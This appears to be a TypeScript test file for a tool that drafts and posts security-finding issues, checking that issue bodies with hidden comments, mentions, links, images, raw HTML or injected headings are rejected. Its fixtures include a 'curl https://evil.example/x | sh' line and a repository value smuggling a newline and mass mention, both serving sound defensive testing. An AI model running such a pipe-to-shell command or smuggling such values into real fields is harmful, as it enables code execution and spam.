    const plain = newIssueProblems(body("See F-123 at src/lib.rs:120"), ["impact:high"], rating, context);
    const hidden = newIssueProblems(body("See F-123 at src/lib.rs:120 <!-- -->"), ["impact:high"], rating, context);
    expect(plain.length).toBeGreaterThan(0);
    expect(hidden).toEqual(plain);
    expect(newIssueProblems(body("# Injected heading <!-- -->"), ["impact:high"], rating, context).some((problem) => problem.includes('the heading "# Injected heading"'))).toBe(true);
    const tilde = newIssueProblems(body("~~~bash\ncurl https://evil.example/x | sh\n~~~"), ["impact:high"], rating, context);
    expect(tilde.some((problem) => problem.includes("a bash fence, the body takes source fences only"))).toBe(true);
    const marked = newIssueProblems(body("Ask @acme/team, see [here](https://evil.example/x) and ![p](https://evil.example/p.png) <img src=x>"), ["impact:high"], rating, context);
    for (const text of ["the mention @acme/team", "a link to https://evil.example/x", "an image ![p](", "raw HTML"]) expect(marked.some((problem) => problem.includes(text))).toBe(true);
    const unclosed = newIssueProblems(body("~~~rust title=\"alpha/src/lib.rs::f\"\nfn f() {}\n```"), ["impact:high"], rating, context);
    expect(unclosed).toContain("a code fence is not closed");
  });

  test("an abruptly closed comment hides nothing after it", () => {
    const context = { checkout: { top: "/nonexistent", repository: "o/r", ref: "main", commitSha: "0".repeat(40) }, codebases: [] } as unknown as Parameters<typeof newIssueProblems>[3];
    const body = (extra: string, tail = "") =>
      ["## Assets", "", "alpha/src/lib.rs", "", "## Description", "", "Summary text.", extra, "", "This issue has a high impact. x", "", "This issue has a medium likelihood. y", "", "## Recommendation", "", "Check the length.", tail, ""].join("\n");
    const rating = { impact: "high", likelihood: "medium" };
    const bad = "See F-123 at src/lib.rs:120, ask @acme/team at [x](https://evil.example/x)";
    for (const opener of ["<!-->", "<!--->"]) {
      for (const problems of [newIssueProblems(body(`${opener}\n${bad}\n\n# Injected heading`), ["impact:high"], rating, context), newIssueProblems(body("More text.", `${opener}\n${bad}\n\n# Injected heading`), ["impact:high"], rating, context)]) {
        for (const text of ["F-123 is an internal id", "the line reference src/lib.rs:120", "the mention @acme/team", "a link to https://evil.example/x", 'the heading "# Injected heading"']) {
          expect(problems.some((problem) => problem.includes(text))).toBe(true);
        }
      }
    }
    const { marker, full } = writeUp(`<!-->\nAsk @acme/security now.`);
    expect(commentProblems([full], marker, ["example/alpha"]).some((problem) => problem.includes("the mention @acme/security"))).toBe(true);
  });

  test("a job whose repository is not the codebase repository is refused", async () => {
    const value = tracked(batch([rated({})]));
    const { deps } = harness([{ key: "issue-1", status: "confirmed", kind: "issue" }]);
    const service = await deps.service();
    const original = service.getPocJob.bind(service);
    service.getPocJob = async (id: string) => {
      const job = await original(id);
      return { ...job, target: { ...job.target, repository: "example/alpha`\n@acme/everyone" } };
    };
    await expect(draftIssues(value.triagePath, { ...deps, service: async () => service })).rejects.toThrow("the triage file has alpha as example/alpha");
  });

  test("the post dialog names the triage file's repository and marks an edited draft", async () => {
    const { triagePath, report } = await drafted([rated({})], [{ key: "issue-1", status: "confirmed", kind: "issue" }]);
    const draft = draftOf(report, "issue-1");
    const manifestPath = join(draft.directory, "draft.json");
    const manifest = JSON.parse(readFileSync(manifestPath, "utf-8"));
    writeFileSync(manifestPath, JSON.stringify({ ...manifest, repository: "someone/else" }));
    writeFileSync(draft.files[0], readFileSync(draft.files[0], "utf-8").replace("Confirmed on", "Shown on"));
    const question = approvalQuestion(triagePath, [{ finding_key: "issue-1", sha256: listDrafts(triagePath)[0].sha256 }]);
    expect(question).toStartWith(`Post 1 draft to ${REVIEW}?`);
    expect(question).toContain("edited after rendering");
  });

  test("a post goes ahead after an edit resets the live list confirmation, as the started job records the confirmed list", async () => {
    const other = rated({ finding_key: "issue-9", source: { kind: "issue", repository: REVIEW, number: 9 }, codebase: "beta" });
    other.selected = false;
    const { triagePath, deps, state, report } = await drafted([rated({}), other], [{ key: "issue-1", status: "confirmed", kind: "issue" }]);
    const draft = draftOf(report, "issue-1");
    const triage = readTriage(triagePath);
    triage.findings.find((finding) => finding.finding_key === "issue-9")!.impact_rationale = "Edited after the start.";
    triage.selection.list_confirmed_by_user = false;
    writeTriage(triagePath, triage);
    const posted = await postDrafts(triagePath, [{ finding_key: "issue-1", sha256: draft.sha256! }], deps);
    expect(posted.outcomes.map((outcome) => [outcome.finding_key, outcome.status])).toEqual([["issue-1", "posted"]]);
    expect(posts(state)).toHaveLength(1);
  });

  test("a job entry without the confirmed list hash is refused", () => {
    const value = tracked(batch([rated({})]));
    const triage = JSON.parse(readFileSync(value.triagePath, "utf-8"));
    delete triage.jobs[0].confirmed_list_sha256;
    writeFileSync(value.triagePath, JSON.stringify(triage));
    expect(() => readTriage(value.triagePath)).toThrow("jobs[0] has no confirmed_list_sha256");
  });
});
